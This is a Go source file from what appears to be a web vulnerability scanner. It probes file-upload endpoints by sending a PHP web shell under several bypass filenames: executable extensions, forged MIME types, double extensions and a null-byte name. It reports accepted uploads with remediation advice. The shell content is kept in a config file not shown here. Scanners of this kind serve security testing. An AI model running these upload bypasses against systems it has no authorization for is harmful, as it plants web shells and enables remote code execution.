// Package vuln_web: file_upload.go 文件上传主检测。
// 检测上传端点：尝试多种扩展名、MIME 类型、内容组合，判断是否可上传可执行文件。
package vuln_web

import (
	"bytes"
	"fmt"
	"io"
	"mime/multipart"
	"net/http"
	"net/url"
	"strings"
	"time"

	"gosm/lib/config"
	"gosm/lib/core"
	"gosm/lib/utils"
)

// FileUploadScanner 文件上传扫描器
type FileUploadScanner struct {
	client    *http.Client
	userAgent string
	timeout   time.Duration
}

// NewFileUploadScanner 创建扫描器
func NewFileUploadScanner(timeout time.Duration) *FileUploadScanner {
	if timeout <= 0 {
		timeout = 15 * time.Second
	}
	return &FileUploadScanner{
		client:    utils.NewHTTPClient(timeout),
		userAgent: utils.RandomUserAgent(),
		timeout:   timeout,
	}
}

// Scan 对上传端点执行文件上传检测
// uploadURL：上传接口；field：文件字段名
func (f *FileUploadScanner) Scan(uploadURL, field string) ([]core.Vulnerability, error) {
	if field == "" {
		field = "file"
	}
	webShellContent := config.UploadWebShellContent["php"]
	var vulns []core.Vulnerability

	// 1. 直接上传可执行扩展名
	for _, ext := range config.UploadBypassExtensions {
		if v := f.tryUpload(uploadURL, field, "test"+ext, webShellContent, "application/octet-stream"); v != nil {
			vulns = append(vulns, *v)
			break
		}
	}

	// 2. MIME 类型篡改
	if v := f.tryUploadWithMime(uploadURL, field); v != nil {
		vulns = append(vulns, *v)
	}

	// 3. 双扩展名
	for _, ext := range config.UploadBypassDoubleExtensions {
		if v := f.tryUpload(uploadURL, field, ext, webShellContent, "image/jpeg"); v != nil {
			vulns = append(vulns, *v)
			break
		}
	}

	// 4. 空字节
	if v := f.tryUpload(uploadURL, field, "test.php\x00.jpg", webShellContent, "image/jpeg"); v != nil {
		vulns = append(vulns, *v)
	}

	return vulns, nil
}

// tryUpload 尝试上传文件
func (f *FileUploadScanner) tryUpload(uploadURL, field, filename, content, mime string) *core.Vulnerability {
	body := &bytes.Buffer{}
	writer := multipart.NewWriter(body)
	part, err := writer.CreateFormFile(field, filename)
	if err != nil {
		return nil
	}
	if _, err := part.Write([]byte(content)); err != nil {
		return nil
	}
	_ = writer.Close()

	req, err := http.NewRequest("POST", uploadURL, body)
	if err != nil {
		return nil
	}
	req.Header.Set("Content-Type", writer.FormDataContentType())
	req.Header.Set("User-Agent", f.userAgent)

	resp, err := f.client.Do(req)
	if err != nil {
		return nil
	}
	defer resp.Body.Close()
	respBody, _ := io.ReadAll(resp.Body)
	respStr := string(respBody)

	// 上传成功判定：返回 200 且响应中包含路径或成功标志
	if resp.StatusCode == 200 && isUploadSuccess(respStr) {
		return &core.Vulnerability{
			Name:        "任意文件上传",
			Severity:    "critical",
			Category:    "FileUpload",
			Target:      uploadURL,
			Evidence:    fmt.Sprintf("filename=%s mime=%s status=%d", filename, mime, resp.StatusCode),
			Description: fmt.Sprintf("上传端点 %s 接受危险文件 %s，可能导致 WebShell 上传与 RCE", uploadURL, filename),
			Remediation: "使用白名单校验文件扩展名；重命名上传文件；将上传目录设为不可执行；校验文件内容（魔术字节）。",
			References:  []string{"https://owasp.org/www-community/vulnerabilities/Unrestricted_File_Upload"},
			Discovered:  time.Now().Unix(),
		}
	}
	return nil
}

// tryUploadWithMime 尝试通过 MIME 篡改绕过
func (f *FileUploadScanner) tryUploadWithMime(uploadURL, field string) *core.Vulnerability {
	mimes := []string{"image/jpeg", "image/png", "image/gif", "application/pdf", "text/plain"}
	webShellContent := config.UploadWebShellContent["php"]
	for _, m := range mimes {
		if v := f.tryUpload(uploadURL, field, "test.php", webShellContent, m); v != nil {
			return &core.Vulnerability{
				Name:        "文件上传（MIME 绕过）",
				Severity:    "high",
				Category:    "FileUpload",
				Target:      uploadURL,
				Evidence:    fmt.Sprintf("filename=test.php mime=%s accepted", m),
				Description: fmt.Sprintf("上传端点仅校验 MIME 类型，可通过伪造 Content-Type: %s 上传 PHP 文件", m),
				Remediation: "不要信任客户端提供的 Content-Type；使用服务端检测文件真实类型（魔术字节）。",
				References:  []string{"https://owasp.org/www-community/vulnerabilities/Unrestricted_File_Upload"},
				Discovered:  time.Now().Unix(),
			}
		}
	}
	return nil
}

// isUploadSuccess 判断响应是否提示上传成功
func isUploadSuccess(body string) bool {
	lower := strings.ToLower(body)
	hints := []string{
		"upload success", "上传成功", "upload ok", "file saved",
		"\"success\":true", "\"code\":0", "uploaded", "filePath",
		"url\":", "\"path\":", ".php", ".jsp", ".aspx",
	}
	for _, h := range hints {
		if strings.Contains(lower, h) {
			return true
		}
	}
	return false
}

// FindUploadForm 从爬取结果中查找上传表单
func FindUploadForm(results []CrawlResult) (string, string) {
	for _, page := range results {
		for _, form := range page.Forms {
			for _, field := range form.Fields {
				if field.Type == "file" {
					action := form.Action
					if action == "" {
						action = page.URL
					}
					if !strings.HasPrefix(action, "http") {
						if u, err := url.Parse(page.URL); err == nil {
							action = u.ResolveReference(&url.URL{Path: action}).String()
						}
					}
					return action, field.Name
				}
			}
		}
	}
	return "", ""
}
